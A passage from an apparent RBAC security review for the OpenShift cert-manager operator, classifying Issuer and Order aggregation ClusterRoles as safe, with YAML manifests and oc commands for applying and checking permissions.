| `spec.vault.auth.tokenSecretRef`, `appRole`, `clientCertificate`, Kubernetes `secretRef`/`serviceAccountRef`/audiences/role/mount path, AWS auth and role parameters | Secrets/service accounts resolve locally. Token requests require extra RBAC; ambient AWS identity is gated. A tenant cannot grant the controller those privileges by creating an Issuer. Avoid granting token access to identities with authority outside the tenant, and constrain backend policies. |
| `spec.venafi` TPP/cloud endpoints, zone, trust bundle and credential references | Authentication uses local explicit credential references and backend policy; no controller Kubernetes identity or cross-namespace Secret reference is exposed. |
| `status.*` | Separate subresource; neither named main-resource rule grants status update/patch. |

The edit role grants create/update/patch/delete, all present upstream. It does not grant `signers`, `/status`, other resources or ClusterIssuers. Issuance requests remain subject to the backend and any configured approval policy. Only this exact edit role is aggregated to admin/edit; it is not aggregated to view.

**view: Safe.** Proposed manifest: [issuers.cert-manager.io-v1-view.yaml](issuers.cert-manager.io/issuers.cert-manager.io-v1-view.yaml).


- `metadata.*`: read-only under the common authorization analysis above.

- `spec`: `acme`, `ca`, `selfSigned`, `vault`, `venafi`, including every nested member: read-only.

- `status`: `acme`, `conditions`: read-only.


Each of ca/acme/vault/venafi/selfSigned and their nested credentials selectors is read-only. The API returns reference names and issuer/account status, not the referenced Secret or service-account token. External endpoints are not followed as a consequence of GET. The write-path assumptions below are unnecessary for this read-only grant.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: issuers.cert-manager.io-v1-view
  labels:
    security.openshift.io/namespace-escalation: "Safe"
    rbac.authorization.k8s.io/aggregate-to-admin: "true"
    rbac.authorization.k8s.io/aggregate-to-edit: "true"
    rbac.authorization.k8s.io/aggregate-to-view: "true"
rules:
- verbs:
  - get
  - list
  - watch
  apiGroups:
  - cert-manager.io
  resources:
  - issuers
```


Schema evidence: [Issuer schema](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/bundle/manifests/cert-manager.io_issuers.yaml).


Issuer **edit** aggregation manifest ([file](issuers.cert-manager.io/issuers.cert-manager.io-v1-edit.yaml)):

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: issuers.cert-manager.io-v1-edit
  labels:
    security.openshift.io/namespace-escalation: "Safe"
    rbac.authorization.k8s.io/aggregate-to-admin: "true"
    rbac.authorization.k8s.io/aggregate-to-edit: "true"
rules:
- verbs:
  - create
  - update
  - patch
  - delete
  apiGroups:
  - cert-manager.io
  resources:
  - issuers
```

<a id="safe-orders"></a>

### Order (`orders.acme.cert-manager.io`)

**view: Safe.** Proposed manifest: [orders.acme.cert-manager.io-v1-view.yaml](orders.acme.cert-manager.io/orders.acme.cert-manager.io-v1-view.yaml).


- `metadata.*`: read-only under the common authorization analysis above.

- `spec`: `commonName`, `dnsNames`, `duration`, `ipAddresses`, `issuerRef`, `profile`, `replaces`, `request`, including every nested member: read-only.

- `status`: `authorizations`, `certificate`, `failureTime`, `finalizeURL`, `reason`, `state`, `url`: read-only.


CSR, SANs, issuer/profile/replacement fields and ACME URLs/authorizations are readable. Status certificate is public material; no private key or ACME account Secret is returned. Reading an Order does not finalize it or create Challenges.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: orders.acme.cert-manager.io-v1-view
  labels:
    security.openshift.io/namespace-escalation: "Safe"
    rbac.authorization.k8s.io/aggregate-to-admin: "true"
    rbac.authorization.k8s.io/aggregate-to-edit: "true"
    rbac.authorization.k8s.io/aggregate-to-view: "true"
rules:
- verbs:
  - get
  - list
  - watch
  apiGroups:
  - acme.cert-manager.io
  resources:
  - orders
```


Schema evidence: [Order schema](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/bundle/manifests/acme.cert-manager.io_orders.yaml).


## Applying and verifying the changes

The 12 edit/view roles for namespaced CRDs carry the proposed labels; optional grants above are documentation examples, not additional automatically aggregated resources. Review other installed aggregation roles too: adding these labels does not remove already-installed grants from the operator bundle or from unrelated roles. In particular, existing upstream cert-manager aggregation can already grant writes to some of these APIs. This change by itself does not revoke those permissions.


```sh
# Cluster-admin: apply this directory's reviewed roles only after review.
for crd in certificates.cert-manager.io certificaterequests.cert-manager.io \
  issuers.cert-manager.io orders.acme.cert-manager.io challenges.acme.cert-manager.io \
  istiocsrs.operator.openshift.io; do
  oc apply -f "static-cluster-roles/openshift-cert-manager-operator/$crd"
done
# These label queries also include the roles omitted from the table.
oc get clusterroles -l security.openshift.io/namespace-escalation=Safe
oc get clusterroles -l security.openshift.io/namespace-escalation=Escalating
oc get clusterroles -l security.openshift.io/namespace-escalation=IndeterminantEscalating
# Check effective permissions, including grants from every other binding/role.
oc auth can-i get certificates.cert-manager.io -n tenant-a --as=alice
oc auth can-i get certificates.cert-manager.io -n victim --as=alice
oc auth can-i create istiocsrs.operator.openshift.io -n tenant-a --as=alice
oc auth can-i get clusterissuers.cert-manager.io --as=alice
oc get clusterrole admin edit view -o yaml
```


Local validation checks all 12 edit/view manifests parse as ClusterRoles; original role names/rules are unchanged; every in-scope role has exactly one documented classification; namespaced-CRD roles retain classification labels; only the eight Safe roles aggregate; the five Safe readers target admin/edit/view and the three Safe edit roles target admin/edit; every Safe rule is a subset of the upstream allowlist; roles containing any unsupported permission are Escalating; inventory counts match files. Documentation YAML examples are parsed separately. These checks verify the proposed artifacts, not runtime exploit success. No cluster authorization test, controller end-to-end test, external receiver test or issuance test was executed.
